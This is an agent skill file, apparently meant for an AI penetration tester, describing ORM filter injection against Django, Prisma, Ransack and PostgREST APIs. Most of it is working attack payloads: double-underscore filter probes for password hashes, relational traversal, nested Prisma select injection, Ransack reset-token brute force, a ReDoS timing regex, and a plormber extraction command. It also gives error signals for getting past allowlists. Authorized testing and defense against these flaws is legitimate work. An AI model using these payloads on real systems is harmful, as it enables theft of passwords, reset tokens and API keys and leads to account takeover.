---
name: api-orm-leak
description: "ORM filter injection in APIs — exploit Django, Prisma, Ransack, PostgREST filter operators to extract passwords, tokens, API keys via boolean-blind + time-based. Django double-underscore filters, Prisma where, Ransack q[]. plormber."
---

# ORM Leak

**Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..**

Exploit user-controlled ORM query filters to extract sensitive data — passwords, reset tokens, API keys — character by character using boolean and time-based blind injection through ORM operator abuse.

## Directory Structure

```
orm-leak/
├── SKILL.md
├── references/
│   ├── orm-leak-overview.md                                # Attack surface, Django/Prisma/Ransack techniques, exploitation tool
│   ├── django-orm-relational-filtering-attacks.md          # Django double-underscore filter traversal, M2M pivots, ReDoS timing
│   ├── postgrest-database-exfiltration.md                  # PostgREST direct table/column query abuse, RLS bypass
│   ├── prisma-time-based-attacks.md                        # Prisma time-based relational filtering, PostgreSQL planner exploitation, plormber tool
│   ├── ransack-orm-data-exfiltration-character-bruteforce.md  # Ransack *_start matcher, association chain traversal, extraction scripts
│   └── ransack-rails-data-exfiltration.md                  # Ransack search filter data exfiltration, predicate abuse, cross-ORM comparison
└── scripts/
    └── README.md
```

## References

### Overview

- [ORM Leak Overview](references/orm-leak-overview.md) — Django filter operators, Prisma include/select injection, Ransack relational filtering, ReDOS-based time extraction, plormber exploitation tool

### Django

- [Django ORM Relational Filtering Attacks](references/django-orm-relational-filtering-attacks.md) — Double-underscore filter key injection, M2M pivot through auth.Group/Permission, ReDoS timing side channel

### Prisma (Node.js)

- [Prisma ORM Time-Based Relational Filtering Attacks](references/prisma-time-based-attacks.md) — Prisma filter object abuse, boolean-blind and time-based extraction via PostgreSQL planner, plormber automation tool

### Ransack (Rails)

- [Ransack ORM Data Exfiltration via Character-by-Character Brute Force](references/ransack-orm-data-exfiltration-character-bruteforce.md) — `*_start` matcher exploitation, association chain traversal, SQL LIKE wildcards, Python extraction script
- [ORM Search Filter Data Exfiltration via Ransack](references/ransack-rails-data-exfiltration.md) — Ransack predicate abuse, cross-ORM comparison (Hasura, Sequelize), mitigation with ransackable_attributes

### PostgREST

- [PostgREST Database Exfiltration via Direct Table Query Abuse](references/postgrest-database-exfiltration.md) — Direct table/column querying through URI path manipulation, column-level grant bypass, relationship traversal

---

## Penetration Test Workflow

### Phase 1: Reconnaissance

1. **Identify ORM framework** — Fingerprint backend tech (Django/Python, Node.js/Prisma, Rails/Ruby). Check error messages, response headers (`X-Powered-By`), stack traces. See [ORM Leak Overview](references/orm-leak-overview.md)
2. **Map filter/search endpoints** — Identify API endpoints accepting JSON body filters, query string params, search operators (e.g., `/api/users?filter=`, `/api/posts?q[]=`)
3. **Check for known CVEs** — Verify app version against CVE-2023-47117 (Label Studio), CVE-2023-31133 (Ghost CMS), CVE-2023-30843 (Payload CMS), Ransack < 4.0.0

### Phase 2: Enumeration

4. **Test Django ORM operators** — Append double-underscore operators to existing filter keys to probe field accessibility:
   ```json
   {"username": "admin", "password__startswith": "a"}
   {"username": "admin", "password__contains": "x"}
   {"username": "admin", "password__regex": "^a.*"}
   ```
   Different response (200 vs 400, or result vs no result) for hit confirms operator accepted.
5. **Test Django relational traversal** — Walk across model relationships to reach sensitive fields on related models:
   ```json
   {"created_by__user__password__startswith": "p"}
   {"created_by__departments__employees__user__username__startswith": "a"}
   ```
6. **Test Prisma include/select injection** — Send nested `include` or `select` clauses in filter parameters:
   ```json
   {"filter": {"include": {"createdBy": true}}}
   {"filter": {"select": {"createdBy": {"select": {"password": true}}}}}
   ```
7. **Test Ransack operators (Rails)** — Use `_start`, `_cont`, `_eq` suffixes in `q[]` parameters:
   ```
   GET /posts?q[user_reset_password_token_start]=2f
   GET /posts?q[creator_recoveries_key_start]=0
   ```

### Phase 3: Exploitation

8. **Extract data character by character** — Iterate prefix character by character, testing all printable chars at each position using Caido Automate or plormber:
   ```powershell
   # plormber automates boolean/time-based ORM leak extraction
   plormber --url https://target.com/api/endpoint --param "password__startswith" --target-user admin
   ```
9. **Use ReDOS time-based extraction (Django + MySQL)** — Trigger regex backtracking to distinguish hits by response time:
   ```json
   {"created_by__user__password__regex": "^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}
   ```
   Timeout (>2s) = match; fast response = no match.
10. **Harvest complete sensitive field** — Continue char-by-char extraction until full password hash, reset token, or API key recovered

### Phase 4: Documentation & Reporting

11. **Document extraction chain** — Record endpoint, parameter, operator used, number of requests required, extracted data type (hash, token, key)
12. **Assess impact** — Recovering plaintext reset token = critical (direct ATO); recovering password hash requires additional cracking; recovering API key = directly exploitable

> **Adapt to context.** Methodology = starting framework, not rigid checklist. Target-specific knowledge (architecture, framework, observed behaviour, prior findings) overrides — re-prioritise, skip, or modify techniques. If documented techniques yield nothing, step back: target's tech stack, unusual behaviours observed, untested attack variations for this vuln class? Generate and test those hypotheses before concluding.

---

## Key Techniques Quick Reference

| Technique | Method/Tool | Reference |
|-----------|-------------|-----------|
| Django `__startswith` operator | Append to JSON filter key | [Django ORM Attacks](references/django-orm-relational-filtering-attacks.md) |
| Django relational traversal | `__` chained model paths | [Django ORM Attacks](references/django-orm-relational-filtering-attacks.md) |
| Django ReDOS time-based | `__regex` with catastrophic backtracking pattern | [Django ORM Attacks](references/django-orm-relational-filtering-attacks.md) |
| Prisma nested select injection | `{"filter": {"select": {...}}}` | [Prisma Time-Based](references/prisma-time-based-attacks.md) |
| Prisma relational filter | `filter[createdBy][resetToken][startsWith]=XX` | [Prisma Time-Based](references/prisma-time-based-attacks.md) |
| Ransack attribute leak | `q[model_field_start]=XX` (pre-4.0.0) | [Ransack Brute Force](references/ransack-orm-data-exfiltration-character-bruteforce.md) |
| PostgREST direct table query | `/pg/<table>?select=*` | [PostgREST Exfil](references/postgrest-database-exfiltration.md) |
| Automated extraction | plormber tool | [Prisma Time-Based](references/prisma-time-based-attacks.md) |

## Error Signals

| Signal | Meaning | Action |
|--------|---------|--------|
| `Invalid filter field` or 400 on operator | ORM operator blocked — allowlist in place | Try relational traversal or alternate operators (`__contains`) |
| Empty result set vs non-empty result | Boolean oracle confirmed | Proceed with character-by-character extraction |
| Response time > 2s on regex filter | ReDOS time-oracle confirmed (MySQL) | Switch to time-based extraction mode |
| `FieldError: Cannot resolve keyword` (Django) | Field traversal path invalid | Adjust relationship path; check schema via error message |
| Ransack 4.0.0+ returns 400 on sensitive fields | Allowlist enforced | Confirm version; check for custom `ransackable_attributes` overrides |
